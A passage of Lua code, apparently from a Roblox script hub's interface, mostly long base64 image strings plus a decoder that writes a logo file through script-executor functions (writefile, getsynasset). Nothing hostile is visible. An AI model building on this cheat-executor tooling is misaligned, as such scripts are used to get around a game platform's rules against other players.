62huZHGWRw9Dqh3lH7Ej0w/Y9kUQ39WF9wcE/fbRBUt5z8+OxBmAR7SrRihpArIE+Ifv3r8+Xy3h6uiBCzAFcRDoTtFYQBq8mnpalx4pAZUHVsgCgt8cVBVJNumsSAZfZcACP6WBzGzlHZwsyFsc5AsDcJwWs07rQRDF3/FZoEB3tgD75jzcQkyMFFCSxZRBZXhi9rsFQxSDcgVWdcJGYPAN2ulc+5eKTkHb37TM2iofakwok6e7bDmWuzDSqKmwZOigbdlg8Wuv9We0PDqRMtTYfMRziQE4+/C6fVu0odzH14NDFj0JZV6kc/ebeHqFU+9myz4URFwosPhJDC4OxByzNJgAe7Ud7BsoYyk4paGv7hvbhaVdX9FHjQ+N/Vkr5Sj9ZAwAWdSb9nThJTC1GRQQ0K6EPvy7+l81wEF8ArDEHxLQgRJzft4xjK4jz+HRNaEqxpQgaJOY26jUBLmpJb0/1uLvf6Bj0VsouQLdPmFUNGj2sBEbfzJcCVXpbh9JACHKZSQhVs+axwf/11d36L6tr/5vAIv/DT6gbchA0Nte1PtLCnFOUDBYt+WXq0GKQd45lQ7Wq52yAaG6v+El6nTvQf85ACitQquhvE79IYrGKiGY3JFmyM9nvffkQXwzsUel3ZGE16ArfWI3FNQVq9WLgWezeZw2UByfROJJXSup7M5upbh+YsaRkiNyDepFHyCBNWkiseGhNOZWzsbQ5zlGy+theJbQlZWJ/L4GnQKPn9GDInNFtckyv1VNGdrBL5ygDzBthlzJOBUrKnNErDhwaEKkz7x+l8ldtVd98x1aeGh2sfFTNGtleJQp66o7r4l/BqP3m6XzrmJyw+olyRnWDhTqml7ulJ0EDr7v9gzTx2DLnImg0y6uuEJsZiGYzRcflrdv500/d9XU+m08nOFaFArrfFMITcWfrThKUVEWdV7C+ZGE3C9P0aPcuYp4O7m/1pDE3lsUxQfDQx5yTGIQT6Hpbe8Ol90GPW4ucTx9Xm8DSYBWeyDifUUHp7DSlbIoAqzMjYQ93vhzKYpuZ71c8bHjUuPcXFrpOPLlz6Eb/OgEh+4kiT6071P87BpOYzmAZ54gGLVN0vczeUmh9CXDCCAUQ1mFxh0tC9TiozeIKYnUI5BcvRg225smJk/vOxhOXe1dAl7mG4kHShy2IEQ5GM3DlRNFd5WJhOE6AzGFmOvh9fB/fxEWAC0auaIEBtxAvy6tru9Z2Fha1pq5w1pbt8Hqp35TI+80WM/6JhcwiEWDZ0+GNd0ea6D3egMaBJ04b/rRnEYSfKBGH2jadPo5zV339M6kVV+ycaW04+yG3VSWJ0qbZUb9g8KyhJ0kQAzPoWs6zMmC5mb9AQBZoSmzDMma5Dk8unojzVY2qoJmms6FyrIINgFJLnhEqBzMoKxqX46sF5gKpkG/0lNvb3sjpSWH3FYKr/1OKVK9eFttTU3FsujzObJgMKZvUVLya8JQgdJqqC8qgX+pNGZ7VVHxY7RJ5+6t+yQdztNqobTjYOW0VCubn6wawyGktoJx3CXlc66Kp5EeUEsBqwf76Mx+qmgn4wskBMU0BZ0vMf9liakgRxRorfVhiHuGkD9eG3DAPc/N7ONnYCSjgvIoIYZbImsWnqkcJ0s0FAyQDze9H0s4IZzTWBSvtHAiqA56h2Br4VnsIXw7AtST/XRdGkuhwnTXu56ZWqT/TrhKw2/Vs3iPYP7np1HTeV3L/3sPL4XAwDC9YwbJA5bEvX9zL30VPDUKSf5t/wuAwQ8D1jhzNTKHiIFncVcdzlIfAcamjkG5yL17XI0Z/dLeY8StR/pVMVE6XuLh7dSo09mD2fqwdf97f9ncZzB5smEtvFRdw4NFOWm8Q6klRTQYtwlyB8QBWEL43mT7ZBoNjFZc+nPnlPhviYTKLhgfU9YQ9RG4ZgQlCfhLOdYtJjPf53jRiks+Lvic3FxDm2kEJloMjSxohiEShcgwnR/MUOKlXq0oHVXEPVD5WYUTpbBEa3SDECrUij2vBmVjwknweNATQSv+GpodFyerKeiPmZ+o7SOR7FFDDnRLQCdK1AfVsIOhs/4RZxqomY7099Ip8NIJbU9KA6HZODtKhzBuylbK/tsKuX6S8BzPXUezAaz1J0OcSNVQxyyFvUFcDP40NpRI0+1guodzq7v3OTN13hKgj1dmLGh9QGLGPdlRWVD3kG1BnyBficrK8XIx09HkGbAqoJIKRnnHSHvXrO4xIqHbCHKGTB1E+FRVQND39SDYLsdfhE7X370gl4krWobV+bc4qxvbEXMTkUKKHnHA35NgKVlktBr7Ba4sPFAcVCFpEJTg0Fum2ktXFuw0AbsO7ZLpRZOVFI/2ATe8yEPI4Y0mvsMMeP56R66iv6Ab0ZT3dlpGOCOBNejmIDMRZqZw01BcXt1P5sRBT5P+m3RtWJuk+uQeBeuM+l8etEFQMPKWp7a/UaNqbDY03fcgXGtnd6KgJgR7qXVn9GyJqRIYnOSnX/+xJFCJjFu8A/tLK1Vi5dYUCE8HOqt7VlE+gDDXoxnY1r5WWPjrYdeIb6oIgXPOSHaKok1UMgSLLxH+6IhxGCJqRVRyXdQtFOfFv5RPUn2yBeafgkG8QD5JZJaAe694ppK233EWPB29c13qOPJO6UghObz5aBSnToqCSF+rBW7lh5w1Z6fgdqH319fSM94+NbC9OXrxD3UTS8M3kfc8KcOe+5BBvEdSeU+9M1pEVTg2Ge3RszbYvTSoJkxnR9fAwXR6IilyuEMO2CmK+6MYSBmG1y/8QnfXU/dQbxx80sceUuO5euljb5bGO+75g1uko+tAWLpiv0Kh3EajykYzFfYMn3krN0Aze7v2au58tTd45cU5jCgEOe6HD5nZ0BU9RHZjE1TqfZjfxDfeNXDjafu7K404exjIfDgEmKmFmXMgv5WCwpe2gPeu7kNho/M4iP9PW7Laz4HJ8tXyzxKPcvjndXhvFW1DpJgTJ8KUqTwOb39oqk3LZXFPag8PkHflHAiO4dTP24OmaJSXAl9s0BB+uDyvZLqJpRy+6OIQWpYEYJ6VVnd7CLB665xnvGv9TlStw1HkSx6nUORUyIs7T4mdyjrg0W81SyG67+zCA+utcLpESuOJZLb10ZA+NtYXFxwVUxBtWa34Y5KyzrS+XUeCi6V5i1OctuIYlMm8T2MNSBWtb4S+OuSmGN+j/Cxb1IiMQdaQIotOoojEAVvDOjM6JQSm8s0kgbw7Dmx4oRBtYsJcFl4Gbes5Gwpcd8yI+iJs+Lg1H6z4+BpPhX1iAgx47T5i4MXR3XMSd0ocua8sxUI3tlcF7FU1S4y+5IqWANH8DfQ35LK8xe2VK2hC0pldmflseffhODd6Jn9wdDdso9u3xGDhg0qqA3bL45KfHlhb5EZXyUKN87tDuGK0ECbSmiVUSam/oZlBcFXm0tFSF3cbr2M4P4aPKOfpJUGCg515S+rdXKLFfSZDzSgb5Tq5oouURihYcQkQXpZcVnr63mz/cJFo79iA93eOWg+b1kG4K8NLmIDZ/J42jsQ7ZxaUQMDcWttIaRINHoIF7Rd45ZBALe0Lxd+Ir+E6ca2vGCwCDBr8IknkHX3SfZSXyaDKKOeZjFUmFg9/zPEtYMhtA756furJj2c7dLXd1pUtviKFNzz4esOV6UBJafO3/5hzw53nHnIA4rI8G+uaPOUUHfk7rM5AK9TcH5zfN8wyjMDJ+29M211V20iUTE/BgqZp2NCrm34TtocGeE3DdsYiCUp4bv2s8M4kO+/gA6CNCPLyyFHFs/FL7hzVB8VbnTFE41VB/twxmoKyMQwOvsoIPV8DVIcpX3rvSxLe1Oy9KxGWHDp9Ez1XDqNImjqo7iLOUK1Cm44YHYjJRvvbK4eDRmTzo2k4IGLGLEdZwYXnY3aeHCHj7oA840UPcBjCxPo1KaHt5b/5lBVD2wQEvOf342KnpkWGV5+uju7j9xuq7hHvyJFxppf2WtGOeyuuIebN07z8I+xyca0W8fBv+/W9dE3ZijzO7Ep21Tn6E8mPqWSxK07GNz0yrBCgn9UjiKSmpUSBbfB3Q/3S8uJZhEf8NnBvFhKi9Y9rXC3q5qncjDOaHkFk4+wAG3U6KqUNgP4TVHoXSdB60o1u+ebmzEb9/FP/scSdYQ8Zcpll00c/N8Oc6XhdD8Pxq8J3gcMo8FxBS3ZUDVJFR0f7ThTAOaNkX/2ScyuPx0GEQtEUFXU4MDLKt7NMcJG3ry4Wk92lHANEe4pzhGB1VJsZIKXC8v3KcR+XNwR+EQD0ZxSN7r+I8C6c1ggo7ISIbhjsTV9A9+HTSf08P9Ah5F9WwQIyYV6cGApIgncMP0n/rMIJ7kdRJufzWa2hVIg+UaOIZ/pF//xWGoyiFjUAYKV0ieX8yBfeDpfK8FE3d4zATNi8Ro55skQjqgHhPsv0v764Qoqtr3SnGIqT7sNniBtUQBUzWf/MwgHvtFYxJ/VDwveuYtb93Y8BisVAyrJvGQgdQ0zz6BNbz38IxGC/PVoJEMt7yLgleEB8kO36+Hpp1U/0izHaN2lUeoa/4ixZikHVP7mUE8zusMokI1v7YlV6YyQGy74dcfV+KMJvPE1xgeeARrEEpeDqVpook54MSFOEv6mP2nJx7WeIIkIoIHbXg01iu6dKRP1r3xSTeIk8OEQ4ppXuQY6p7kPFX3Ixyw55EN9p+YeOT2ODvOeZ3Q0KSCOP718Or1BAU76D9Wmh75OTEK8pMUXH7CDeK0LOR2aC7f6YYn7l1oUrj5t//0e4/RHmeXJ9rBxeE5WdRO1vxoKmys6KU9YiNd1eE8+88M4lEOT4s1thQB5IdZswmFRPNbTj1OB+0p6qiurTpB7b8K2UPdoz81SUorJ6o+la9PsEHUNpNjAGZ08sMeIMi3SiceEwaqE72udSSMhkLIYxWtAT8B+mhp+MwgPkpzqOsnyOkjeav+/se/petEFFBN0uroJHtcNW+aES19kquan0KDOPnRaVxVP3Ez1CuIRzXpidz/ydMn6to/M4j/ub2GUQk58eTii58ZxP/cXifUT2t4+JlBVH08HO/h9s8M4rPX0ZXR/1fKHj4ziKqHzH9onPir9Y3/J6YgkplUA92wAAAAAElFTkSuQmCC"
	local function b64decode(data)
		local alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
		local map = {}
		for i = 1, #alphabet do map[alphabet:byte(i)] = i - 1 end
		local out, n, buf, bits = {}, 0, 0, 0
		for i = 1, #data do
			local v = map[data:byte(i)]
			if v then
				buf = buf * 64 + v
				bits = bits + 6
				if bits >= 8 then
					bits = bits - 8
					local div = 2 ^ bits
					n = n + 1
					out[n] = string.char(math.floor(buf / div) % 256)
					buf = buf % div
				end
			end
		end
		return table.concat(out)
	end
	local logoImage = ""
	if LOGO_ID ~= "" then
		logoImage = "rbxassetid://" .. LOGO_ID
	else
		pcall(function()
			local getAsset = getcustomasset or getsynasset
			if type(writefile) == "function" and type(getAsset) == "function" then
				writefile("resselmy_dns_logo.png", b64decode(LOGO_B64))
				logoImage = getAsset("resselmy_dns_logo.png")
			end
		end)
	end
	LOGO_B64 = nil
	MINI.logo = logoImage
	-- card background: angel image (falls back to the previous asset if custom assets aren't supported)
	local BG_B64 = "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